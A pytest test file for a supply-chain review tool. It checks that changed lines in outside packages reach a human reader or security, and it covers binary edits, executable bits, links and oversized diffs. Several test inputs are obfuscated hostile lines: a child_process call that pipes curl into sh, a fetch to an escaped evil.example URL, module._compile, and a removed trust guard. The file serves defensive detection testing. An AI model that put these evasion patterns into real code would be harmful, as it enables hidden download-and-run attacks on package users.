"""The rule of the weekly batch: every changed line of an outside package is in the reader's packet or security's to open."""
import json
import random
from dataclasses import replace

import pytest

from sinterlib import outside_packet
from sinterlib.outside_kinds import ASSETS, CODE, TEXT
from sinterlib.outside_registry import Candidate
from sinterlib.outside_scan import Tree, scan
from test_outside_batch import OLD_DAY, World
from test_outside_scan import PNG, row, tree

NAMES = [*(f'a.{ending}' for ending in sorted({*CODE, *TEXT, *ASSETS, 'strange', 'svg', 'node'})), 'package.json', 'uv.lock', 'LICENSE',
         'pyproject.toml', 'package-lock.json', 'requirements.txt', 'hooks/run', 'examples/a.js', '.gitmodules']
LINES = ''.join(f'line {number} of words\n' for number in range(12)).encode()


@pytest.fixture
def world(tmp_path, monkeypatch):
    return World(tmp_path, monkeypatch)


def seen(work, old, new, most_tokens: int = 10 ** 6) -> dict[str, list[str]]:
    """Per changed path every line a reader or security gets of it: its place in the packet, its .diff, its flags."""
    result = scan(old, new, row())
    change = outside_packet.Change(old, new, result, work)
    packet = outside_packet.packet(row(), '1', Candidate('2', 'h', None, '', ()), change, (), []).filled(most_tokens, 10 ** 6)
    found = {path: [f'{flag.rule} {flag.text}' for flag in result.flags if flag.path == path] for path in result.changed}
    path = ''
    for line in packet.whole().split('\n'):
        path = '' if line.startswith('## ') else line[4:] if line.startswith('### ') else path
        if path:
            found[path].append(line)
    for path in {flag.path for flag in result.flags} | packet.unread.keys():
        found[path] += (packet.difference(path) or '').split('\n')[6:]
    return found


def test_a_changed_byte_in_any_kind_of_file_is_seen_and_which_one_it_is(tmp_path):
    chance = random.Random(831)
    old = {path: PNG + LINES if path.rpartition('.')[2] in ASSETS else LINES for path in NAMES}
    for _ in range(12):
        versions = [dict(old), dict(old)]
        for path, data in old.items():
            place = chance.randrange(len(data))
            for version, value in zip(versions, chance.sample([value for value in range(256) if value != data[place]], 2)):
                version[path] = data[:place] + bytes([value]) + data[place + 1:]
        one, other = (seen(tmp_path, tree(old), tree(version)) for version in versions)
        for path in NAMES:
            assert one[path] and other[path] and one[path] != other[path], (path, versions[0][path], versions[1][path])


GUARD = 'if (!trusted) return'
DEAD = '/*\nrequire("child_process").exec(x);\n*/\n'


@pytest.mark.parametrize('old, new, path, line', [
    ({'examples/a.js': 'evil', 'lib/index.js': 'let a'}, {'examples/a.js': 'evil', 'lib/index.js': 'evil'}, 'lib/index.js', '+1|evil'),
    ({'examples/a.js': 'evil'}, {'lib/index.js': 'evil'}, 'lib/index.js', '+1|evil'),
    ({'a.js': f'{GUARD}\nrun()'}, {'a.js': 'run()'}, 'a.js', f'-1|{GUARD}'),
    ({'a.js': f'{GUARD}\nrun()'}, {'a.js': 'run()\nfetch(u)'}, 'a.js', f'-1|{GUARD}'),
    ({'a.js': 'a\nb'}, {'a.js': b'a\n\xff'}, 'a.js', '+2|\\xff'),
    ({'a.sh': '# a\nb'}, {'a.sh': '# a\rb'}, 'a.sh', '+1|# a\\r'),
    ({'a.js': '\n' * 20 + 'x'}, {'a.js': '\n' * 10 + '`\n' + '\n' * 10 + 'x'}, 'a.js', '+11|`'),
    ({'a.js': 'evil'}, {'a.js': 'evil', 'b.js': 'evil'}, 'b.js', '+1|evil'),  # a copy of a file that stays
    ({'a.js': '1\n2\n3\n4\n5\n6\n7'}, {'a.js': '1\n2\n3\n4\n5\n6\nx'}, 'a.js', ' 2|2'),  # five lines around
    # Inputs of the last review that no rule matches.
    ({'a.py': ''}, {'a.py': "sys.path += ['logo.png']"}, 'a.py', "+1|sys.path += ['logo.png']"),
    ({'a.js': ''}, {'a.js': "require('chi\\ld_process').execSync('cur\\l x|s\\h')"}, 'a.js', "+1|require('chi\\ld_process').execSync('cur\\l x|s\\h')"),
    ({'a.sh': ''}, {'a.sh': 'bash "$icon"'}, 'a.sh', '+1|bash "$icon"'),
    ({'a.js': ''}, {'a.js': "module._compile(text, 'x.js')"}, 'a.js', "+1|module._compile(text, 'x.js')"),
    ({'a.js': DEAD}, {'a.js': 'const t = `\n' + DEAD.replace('/*', '/*`;').replace('*/', '`*/`;')}, 'a.js', '+1|const t = `'),
    ({'a.py': ''}, {'a.py': '# /// script\n# "depend\\u0065ncies" = ["evil"]\n# ///'}, 'a.py', '+2|# "depend\\u0065ncies" = ["evil"]'),
    ({'a.sql': ''}, {'a.sql': '1Upload 2the 3whole 4folder'}, 'a.sql', '+1|1Upload 2the 3whole 4folder'),
    ({'a.js': 'fetch(u)'}, {'a.js': "fetch(u)\nu = 'https\\x3a//evil.example'"}, 'a.js', "+2|u = 'https\\x3a//evil.example'"),
    ({'a.js': ''}, {'a.js': "s.src = './a.woff'; s.charset = 'utf-16le'"}, 'a.js', "+1|s.src = './a.woff'; s.charset = 'utf-16le'"),
])
def test_a_line_that_was_once_missed_is_seen(tmp_path, old, new, path, line):
    assert line in seen(tmp_path, tree(old), tree(new))[path]


def test_an_image_an_execute_bit_and_line_ends_are_told(tmp_path):
    old, new = tree({'a.png': PNG, 'a.sh': 'x', 'b.js': 'x\ny\n'}), tree({'a.png': PNG + b'PK\5\6', 'a.sh': 'x', 'b.js': 'x\r\ny\r\n'})
    result = scan(old, replace(new, executable=frozenset({'a.sh'})), row())
    assert [(flag.rule, flag.path) for flag in result.flags] == [('unreadable', 'a.png'), ('executable', 'a.sh')]
    about = outside_packet.Change(old, new, result, tmp_path).about
    assert about == {'a.png': '- a.png: changed, image or font', 'a.sh': '- a.sh: changed, now executable',
                     'b.js': '- b.js: changed, line ends or a byte order mark changed'}


@pytest.mark.parametrize('old, new, about, line', [
    (tree({}, l='1'), Tree({}, {}.get, {'l': '2'}, {'l': 'a/b.md'}), 'changed, a link or submodule', '| a/b.md'),
    (tree({'l': 'x'}), Tree({}, {}.get, tree({'l': 'x'}).hashes, {'l': 'a/b.md'}), 'changed, a link or submodule', '| a/b.md'),
    (tree({}, l=tree({'l': 'x'}).hashes['l']), tree({'l': 'x'}), 'changed, +1 -0 lines, agent text, code', '+1|x'),
    (tree({'l': 'x', 'k': 'y'}), tree({'k': 'y'}), 'removed', ''),
    (tree({'k': 'y'}, l='1'), tree({'k': 'y'}), 'removed', ''),
])
def test_a_link_a_file_in_place_of_one_and_what_is_gone_are_told(tmp_path, old, new, about, line):
    result = scan(old, new, row())
    change = outside_packet.Change(old, new, result, tmp_path)
    text = outside_packet.packet(row(), '1', Candidate('2', 'h', None, '', ()), change, (), []).whole()
    assert result.changed == ['l'] and change.about == {'l': f'- l: {about}'} and f'\n- l: {about}\n' in text.replace(', with security', '')
    assert f'\n{line}\n' in text


def test_a_long_line_is_whole_in_the_difference_security_reads(tmp_path):
    old, new = '0123456789' * 700, '0123456789' * 699 + 'evil'
    lines = seen(tmp_path, tree({'a.js': old}), tree({'a.js': new}))['a.js']
    start = lines.index('+1|' + new[:1000])
    assert ''.join(line.partition('|')[2] for line in lines[start:start + 7]) == new


def test_code_that_does_not_fit_is_securitys_the_largest_first_and_holds_nothing_back(world):
    old = {'a.md': '1', 'gone/x.js': '1', 'k.md': '1'}
    world.source('x', old, {'a.md': '2', **{f'{size}.js': 'let a = 1\n' * size for size in (10, 200, 400)}, 'f.js': 'fetch(u)'},
                 not_carried=['gone'])
    world.save(large_tokens=2000)
    assert (world.run()['x'].state, world.folder.name) == ('read', 'batch1')
    packet = (world.folder / 'x.md').read_text(encoding='utf-8')
    assert '- 400.js: new, +400 -0 lines, code, too large to show, with security\n' in packet
    assert '### 200.js' in packet and '### 400.js' not in packet
    flags = json.loads((world.folder / 'x.flags.json').read_text(encoding='utf-8'))
    unread, = (flag for flag in flags if flag['rule'] == 'unread')
    assert (unread['path'], unread['line']) == ('400.js', 0) and unread['text'].endswith(' 1473 tokens of difference')
    files = json.loads((world.folder / 'batch.json').read_text(encoding='utf-8'))['files'].values()
    about, = (about for about in files if about['path'] == '400.js')
    assert '\n+400|let a = 1\n' in (world.folder / about['diff']).read_text(encoding='utf-8')
    least = outside_packet.tokens_of(packet.partition('## Code without')[0]) + 5
    world.learned('x')['seen'][0]['date'] = OLD_DAY
    world.save(large_tokens=least)  # no room for any code: still no hold
    assert world.run()['x'].state == 'read' and '### 10.js' not in (world.folder / 'x.md').read_text(encoding='utf-8')
    world.save(large_tokens=100)
    assert world.run()['x'].reason == 'too large'


def test_more_files_than_a_packet_can_list_are_held(world):
    world.source('x', {'a.js': '1'}, {f'{number}.js': 'x\n' * 9 for number in range(60)})
    world.save(packet_tokens=1000)
    assert world.run()['x'].reason == 'too many changed files to list in a packet'


def test_the_list_every_part_repeats_counts_as_the_sources_size(world):
    world.source('x', {'a.md': '1'}, {f'{number}.js': 'let a = 1\n' * 60 for number in range(40)})
    world.save(packet_tokens=2400, large_tokens=7200)
    assert 5500 < world.run()['x'].tokens <= 7200


def test_every_packet_says_where_it_ends_and_dense_text_counts_as_what_it_costs(world):
    world.source('x', {'a.md': '1'}, {'a.md': ('\u6f22' * 90 + '\n') * 40})
    world.save()
    single = world.run()['x']
    assert single.state == 'read' and 3600 < single.tokens < 4200
    world.save(packet_tokens=1000, large_tokens=20000)
    split = world.run()['x']
    assert split.state == 'large' and len(split.packets) > 4
    for number, name in [(1, None), *enumerate(split.packets, 1)]:
        text = (world.folder.with_name('batch1') / 'x.md' if name is None else world.folder / name).read_text(encoding='utf-8')
        assert text.endswith(f'\nend of part {number}\n') and text.count('\nend of part ') == 1
        assert text.split('\n')[1] == f'This file has {text.count(chr(10))} lines, the last one is `end of part {number}`.'
        assert name is None or outside_packet.tokens_of(text) <= 1000


def test_files_no_machine_gets_are_one_line(world):
    world.source('x', {'a.md': '1', 't/a.js': '1', 't/b.js': '1'}, {'a.md': '2', 't/a.js': '2', 't/c.js': '1'}, not_carried=['t'])
    world.save()
    world.run()
    packet = (world.folder / 'x.md').read_text(encoding='utf-8')
    assert '- not carried here, so not shown: 2 changed files\n' in packet and 't/a.js' not in packet
